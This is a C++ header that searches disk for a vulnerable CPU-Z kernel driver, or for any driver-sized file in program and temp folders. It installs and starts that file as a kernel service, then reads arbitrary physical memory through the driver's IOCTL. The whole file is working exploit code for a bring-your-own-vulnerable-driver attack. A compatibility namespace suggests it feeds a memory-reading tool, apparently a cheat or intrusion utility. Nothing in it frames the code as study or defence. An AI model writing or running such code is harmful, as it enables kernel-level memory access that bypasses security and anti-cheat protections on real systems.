// Driver/CPUZDriver.h
#pragma once
#include <windows.h>
#include <iostream>
#include <vector>
#include <string>
#include <filesystem>

#pragma pack(push, 1)
struct PhysMemRequest {
    DWORD highPart;
    DWORD lowPart;
    DWORD sizeToRead;
    BYTE data[1024];
};
#pragma pack(pop)

class CPUZDriver {
private:
    HANDLE hDevice;
    const DWORD IOCTL_READ_PHYS = 0x9c402540;
    bool initialized;
    std::string currentDriverName;

public:
    CPUZDriver() : hDevice(INVALID_HANDLE_VALUE), initialized(false) {}

    bool Initialize() {
        // First, try to find and load the vulnerable driver
        std::string driverPath = FindVulnerableDriver();
        if (!driverPath.empty()) {
            std::cout << "[+] Found vulnerable driver file: " << driverPath << std::endl;
            if (LoadDriverFromDisk(driverPath)) {
                std::cout << "[+] Successfully loaded vulnerable driver" << std::endl;
            }
        }

        // Try all possible device names (both protected and vulnerable)
        const wchar_t* deviceNames[] = {
            L"\\\\.\\Global\\cpuulndrv_21328",  // Vulnerable driver
            L"\\\\.\\cpuulndrv_21328",
            L"\\\\.\\Global\\CPUZ162",           // Protected driver
            L"\\\\.\\CPUZ162",
            L"\\\\.\\Global\\CPUDZ",
            L"\\\\.\\CPUDZ",
            L"\\\\.\\Global\\CPUZDriver",
            L"\\\\.\\CPUZDriver"
        };

        for (int i = 0; i < sizeof(deviceNames) / sizeof(deviceNames[0]); i++) {
            hDevice = CreateFileW(
                deviceNames[i],
                GENERIC_READ | GENERIC_WRITE,
                0, NULL, OPEN_EXISTING, 0, NULL
            );

            if (hDevice != INVALID_HANDLE_VALUE) {
                std::wcout << L"[+] Connected to CPU-Z driver at: " << deviceNames[i] << std::endl;
                initialized = true;
                return true;
            }
        }

        // If still not found, try to find ANY driver file in the CPU-Z folder
        driverPath = FindAnyDriverFile();
        if (!driverPath.empty()) {
            std::cout << "[+] Found driver file: " << driverPath << std::endl;
            if (LoadDriverFromDisk(driverPath)) {
                Sleep(1000);
                // Try to connect again
                for (int i = 0; i < sizeof(deviceNames) / sizeof(deviceNames[0]); i++) {
                    hDevice = CreateFileW(
                        deviceNames[i],
                        GENERIC_READ | GENERIC_WRITE,
                        0, NULL, OPEN_EXISTING, 0, NULL
                    );

                    if (hDevice != INVALID_HANDLE_VALUE) {
                        std::wcout << L"[+] Successfully loaded and connected to driver at: " << deviceNames[i] << std::endl;
                        initialized = true;
                        return true;
                    }
                }
            }
        }

        std::cout << "[!] CPU-Z driver not found. Error: " << GetLastError() << std::endl;
        return false;
    }

    std::string FindVulnerableDriver() {
        std::vector<std::string> searchPaths = {
            "C:\\ProgramData\\CPUID Software\\cpu-z\\",
            "C:\\Program Files\\CPUID\\CPU-Z\\"
        };

        for (const auto& path : searchPaths) {
            try {
                if (!std::filesystem::exists(path)) continue;

                for (const auto& entry : std::filesystem::directory_iterator(path)) {
                    if (entry.is_regular_file()) {
                        std::string filename = entry.path().filename().string();
                        // Look for files that start with "cpuulndrv" or are suspicious
                        if (filename.find("cpuulndrv") != std::string::npos) {
                            std::cout << "[*] Found vulnerable driver candidate: " << entry.path().string() << std::endl;
                            return entry.path().string();
                        }
                    }
                }
            }
            catch (const std::exception& e) {
                std::cout << "[!] Error searching " << path << ": " << e.what() << std::endl;
            }
        }
        return "";
    }

    std::string FindAnyDriverFile() {
        std::vector<std::string> searchPaths = {
            "C:\\ProgramData\\CPUID Software\\cpu-z\\",
            "C:\\Program Files\\CPUID\\CPU-Z\\",
            ".\\",
            "C:\\Windows\\Temp\\"
        };

        for (const auto& path : searchPaths) {
            try {
                if (!std::filesystem::exists(path)) continue;

                for (const auto& entry : std::filesystem::directory_iterator(path)) {
                    if (entry.is_regular_file()) {
                        std::string filename = entry.path().filename().string();
                        std::string extension = entry.path().extension().string();
                        auto fileSize = std::filesystem::file_size(entry.path());

                        // Look for driver-sized files (30KB - 500KB)
                        if (fileSize > 30000 && fileSize < 500000) {
                            if (extension == ".sys" || extension == ".bin" || extension == ".drv" || extension.empty()) {
                                std::cout << "[*] Found potential driver: " << filename << " (" << fileSize << " bytes)" << std::endl;
                                return entry.path().string();
                            }
                        }
                    }
                }
            }
            catch (const std::exception& e) {
                // Silent fail
            }
        }
        return "";
    }

    bool LoadDriverFromDisk(const std::string& driverPath) {
        std::wstring wDriverPath(driverPath.begin(), driverPath.end());

        SC_HANDLE hSCM = OpenSCManagerW(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
        if (!hSCM) {
            std::cout << "[!] Failed to open Service Control Manager. Error: " << GetLastError() << std::endl;
            return false;
        }

        // Extract just the filename for the service name
        std::filesystem::path path(driverPath);
        std::string serviceNameStr = "VulnDrv_" + path.stem().string();
        std::wstring serviceName(serviceNameStr.begin(), serviceNameStr.end());

        SC_HANDLE hService = CreateServiceW(
            hSCM,
            serviceName.c_str(),
            L"Vulnerability Driver",
            SERVICE_START | DELETE | SERVICE_STOP,
            SERVICE_KERNEL_DRIVER,
            SERVICE_DEMAND_START,
            SERVICE_ERROR_IGNORE,
            wDriverPath.c_str(),
            NULL, NULL, NULL, NULL, NULL
        );

        if (!hService && GetLastError() == ERROR_SERVICE_EXISTS) {
            hService = OpenServiceW(hSCM, serviceName.c_str(), SERVICE_START | DELETE);
        }

        if (!hService) {
            std::cout << "[!] Failed to create/open service. Error: " << GetLastError() << std::endl;
            CloseServiceHandle(hSCM);
            return false;
        }

        bool started = StartService(hService, 0, NULL);
        if (!started) {
            DWORD lastError = GetLastError();
            if (lastError == ERROR_SERVICE_ALREADY_RUNNING) {
                started = true;
                std::cout << "[*] Driver service was already running" << std::endl;
            }
            else {
                std::cout << "[!] Failed to start driver service. Error: " << lastError << std::endl;
            }
        }

        CloseServiceHandle(hService);
        CloseServiceHandle(hSCM);

        Sleep(500);
        return started;
    }

    std::vector<BYTE> ReadPhysicalMemory(DWORD64 physicalAddress, DWORD size) {
        std::vector<BYTE> result;

        if (!initialized || size == 0 || size > 1024) {
            return result;
        }

        PhysMemRequest request = {};
        request.highPart = (DWORD)(physicalAddress >> 32);
        request.lowPart = (DWORD)(physicalAddress & 0xFFFFFFFF);
        request.sizeToRead = size;

        DWORD bytesReturned = 0;
        BOOL success = DeviceIoControl(
            hDevice,
            IOCTL_READ_PHYS,
            &request, 12,
            &request, sizeof(request),
            &bytesReturned,
            NULL
        );

        if (success && bytesReturned >= size) {
            result.assign(request.data, request.data + size);
        }

        return result;
    }

    bool ReadPhysicalMemoryRaw(DWORD64 physicalAddress, void* output, DWORD size) {
        if (!initialized || size > 1024) return false;

        PhysMemRequest request = {};
        request.highPart = (DWORD)(physicalAddress >> 32);
        request.lowPart = (DWORD)(physicalAddress & 0xFFFFFFFF);
        request.sizeToRead = size;

        DWORD bytesReturned = 0;
        BOOL result = DeviceIoControl(
            hDevice,
            IOCTL_READ_PHYS,
            &request, 12,
            &request, sizeof(request),
            &bytesReturned,
            NULL
        );

        if (result && bytesReturned >= size) {
            memcpy(output, request.data, size);
            return true;
        }

        return false;
    }

    template<typename T>
    T Read(DWORD64 physicalAddress) {
        T result = {};
        ReadPhysicalMemoryRaw(physicalAddress, &result, sizeof(T));
        return result;
    }

    void Cleanup() {
        if (hDevice != INVALID_HANDLE_VALUE) {
            CloseHandle(hDevice);
            hDevice = INVALID_HANDLE_VALUE;
        }
        initialized = false;
    }

    bool IsInitialized() { return initialized; }
};

// Global instance
extern CPUZDriver g_cpuDriver;

// CPUZ namespace for Memory.h compatibility
namespace CPUZ {
    inline std::vector<BYTE> readPhysicalMemory(DWORD64 address, DWORD size) {
        return g_cpuDriver.ReadPhysicalMemory(address, size);
    }

    inline bool readPhysicalMemoryRaw(DWORD64 address, void* output, DWORD size) {
        return g_cpuDriver.ReadPhysicalMemoryRaw(address, output, size);
    }

    template<typename T>
    inline T read(DWORD64 address) {
        return g_cpuDriver.Read<T>(address);
    }
}